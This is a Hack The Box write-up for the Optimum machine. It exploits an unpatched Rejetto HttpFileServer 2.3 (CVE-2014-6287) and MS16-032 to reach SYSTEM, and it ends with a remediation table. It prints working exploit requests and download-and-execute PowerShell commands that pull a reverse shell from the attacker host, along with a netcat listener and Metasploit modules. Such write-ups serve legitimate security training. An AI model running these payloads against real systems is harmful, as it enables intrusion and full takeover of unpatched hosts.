# Hack The Box — Optimum

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Windows Server 2012 R2 (64-bit)
**Target IP:** 10.10.10.8
**Skills:** Rejetto HttpFileServer 2.3 null-byte macro-injection remote code execution (CVE-2014-6287), Nishang PowerShell reverse shell delivery, MS16-032 Secondary Logon Handle local privilege escalation (CVE-2016-0099)
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
Optimum is a clean two-step box: a single web service running an outdated version of Rejetto's HttpFileServer is vulnerable to a well-documented remote command-execution bug triggered through its built-in search/scripting macro syntax, giving a foothold with no authentication required. From there, the host's complete lack of patches is confirmed with Sherlock, and a specific known kernel-adjacent local privilege-escalation exploit (MS16-032) takes the session straight to SYSTEM. The exploitation is shown here both manually and via the equivalent Metasploit modules, since the notes covered both approaches.

## Enumeration

### Nmap
Only one port is open:

| Port | Service |
|------|---------|
| 80 | HTTP (Rejetto HttpFileServer) |

Nmap's OS fingerprinting identifies the host as Windows directly from the TCP/IP stack behavior.

### Web enumeration
The site is an instance of **HttpFileServer (HFS)** with a login form; common default credentials don't work. The page footer discloses the exact version in use: **HFS 2.3**.

## Initial Access

**Technique: Rejetto HttpFileServer 2.3 — null-byte macro-injection remote command execution (CVE-2014-6287)**

Searching for known vulnerabilities against this exact version/product name in `searchsploit` returns a direct hit, also tracked as **CVE-2014-6287**. HFS includes an internal templating/scripting language used to build dynamic pages (supporting constructs like `{.exec|...}` to run a macro), and the vulnerable component — `findMacroMarker` in `parserLib.pas` — fails to properly terminate its parsing when it encounters a **null byte (`%00`)** inside a request to the `search` parameter. Because the parser keeps processing macro syntax past the point where it should have stopped, an attacker can smuggle a `{.exec|...}` macro invocation into what should be plain search-query text, and HFS will execute the embedded macro's command on the underlying OS — all with **no authentication required**, since the search function itself has never needed any.

```bash
searchsploit -x windows/webapps/49125.py
```
confirms the exact payload structure needed:
```
/?search={.+exec|[url-encoded command].}
```
A quick, verifiable proof-of-concept is run first — pinging the attacker's own machine while watching for the ICMP traffic, rather than assuming a shell payload will simply work on the first try:
```bash
sudo tcpdump -i tun0 icmp and src 10.10.10.8
```
```
http://10.10.10.8/?search=%00{.+exec|cmd.exe+/c+ping+/n+1+10.10.14.54.}
```
Seeing the ping arrive in the `tcpdump` capture confirms command execution. From here, a Nishang PowerShell one-liner (`Invoke-PowerShellTcpOneLine.ps1`, edited for the correct callback IP/port and saved as `rev.ps1` for easy URL embedding) is hosted on a local Python web server, and the same macro-injection technique is used to have the target download and execute it directly via PowerShell rather than `cmd.exe`:
```
http://10.10.10.8/?search=%00{.exec|C%3a\Windows\sysnative\WindowsPowerShell\v1.0\powershell.exe+IEX(New-Object+Net.WebClient).downloadString('http%3a//10.10.14.10/rev.ps1').}
```
```bash
rlwrap nc -lnvp 443
```
This returns a shell as `kostas`.

*(Equivalently, the same vulnerability has a ready-made Metasploit module, used here as an alternative path to the identical outcome: `use exploit/windows/http/rejetto_hfs_exec`, with `RHOSTS`, `LHOST`/`LPORT`, and `payload windows/x64/meterpreter/reverse_tcp` set, returns a Meterpreter session as `kostas` directly, confirmed with `getuid`.)*

User flag: `[REDACTED]`

## Privilege Escalation

**Technique: MS16-032 — Windows Secondary Logon Handle privilege escalation (CVE-2016-0099)**

WinPEAS confirms the host is **Windows Server 2012 R2, 64-bit**, with no further obviously exploitable misconfigurations beyond the credentials already in hand. Rather than guessing at individual missing patches, **Sherlock** — a PowerShell script purpose-built for checking a host's patch level against a known list of Windows local-privilege-escalation CVEs — is run instead:
```powershell
IEX(New-Object Net.WebClient).downloadstring('http://10.10.14.54/Sherlock.ps1')
```
It reports the host as vulnerable to three advisories — **MS16-032**, **MS16-034**, and **MS16-135** — of which MS16-032 is the one pursued here, since a reliable public exploit script for it already exists.

MS16-032 is a **race condition in the Windows Secondary Logon service**: when a lower-privileged process requests a new logon session via `CreateProcessWithLogonW` (or similar), under specific timing conditions the service fails to correctly apply the intended lower-privilege token to the spawned process before that process can act — allowing an attacker to race the window and have their own code execute with a token at a higher privilege level (commonly `NT AUTHORITY\SYSTEM`) than should have been granted. It's also specifically noted as **"not supported on 64-bit systems" in some Sherlock output** for related checks, yet the dedicated PowerShell PoC (`Invoke-MS16032.ps1`) for this specific CVE does work here regardless, since it was written to handle the 64-bit case directly.
```powershell
IEX(New-Object Net.WebClient).downloadstring('http://10.10.14.54/Invoke-MS16032.ps1')
```
With the script downloaded, it's invoked with a command to run on success — reusing the already-prepared Nishang reverse shell:
```powershell
Invoke-MS16032 -Command "iex(New-Object Net.WebClient).DownloadString('http://10.10.14.54/rev.ps1')"
```
This wins the race condition and spawns the reverse shell with `NT AUTHORITY\SYSTEM` privileges.

*(The equivalent Metasploit path: with a Meterpreter session already established from the initial Rejetto exploit, `post/multi/recon/local_exploit_suggester` is run first but yields limited results against this 64-bit target; cross-referencing the `sysinfo` output manually against known CVEs for Server 2012 R2 leads to the same MS16-032 finding, exploited directly via `exploit/windows/local/ms16-032_secondary_logon_handle_privesc` against the backgrounded session, which likewise returns a SYSTEM shell.)*

Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Rejetto HFS 2.3 null-byte macro injection (CVE-2014-6287) | The macro parser's marker-detection logic failed to stop processing at a null byte embedded in the `search` parameter, allowing unauthenticated command execution | Upgrade to HFS ≥ 2.3c (or migrate off HFS entirely, as the project is effectively abandoned); never expose this application directly to an untrusted network |
| Fully unpatched OS (MS16-032 / CVE-2016-0099) | Secondary Logon service's race-condition handling of privilege tokens allowed local privilege escalation to SYSTEM | Apply MS16-032 and maintain a regular patch cadence generally; disable the Secondary Logon service where it isn't operationally required |

## Tools Used
- Nmap
- Searchsploit (CVE-2014-6287 PoC reference)
- tcpdump (exploit verification)
- Nishang (`Invoke-PowerShellTcpOneLine.ps1`)
- WinPEAS
- Sherlock
- Invoke-MS16032.ps1
- Metasploit Framework (`exploit/windows/http/rejetto_hfs_exec`, `local_exploit_suggester`, `exploit/windows/local/ms16-032_secondary_logon_handle_privesc`) — alternative path
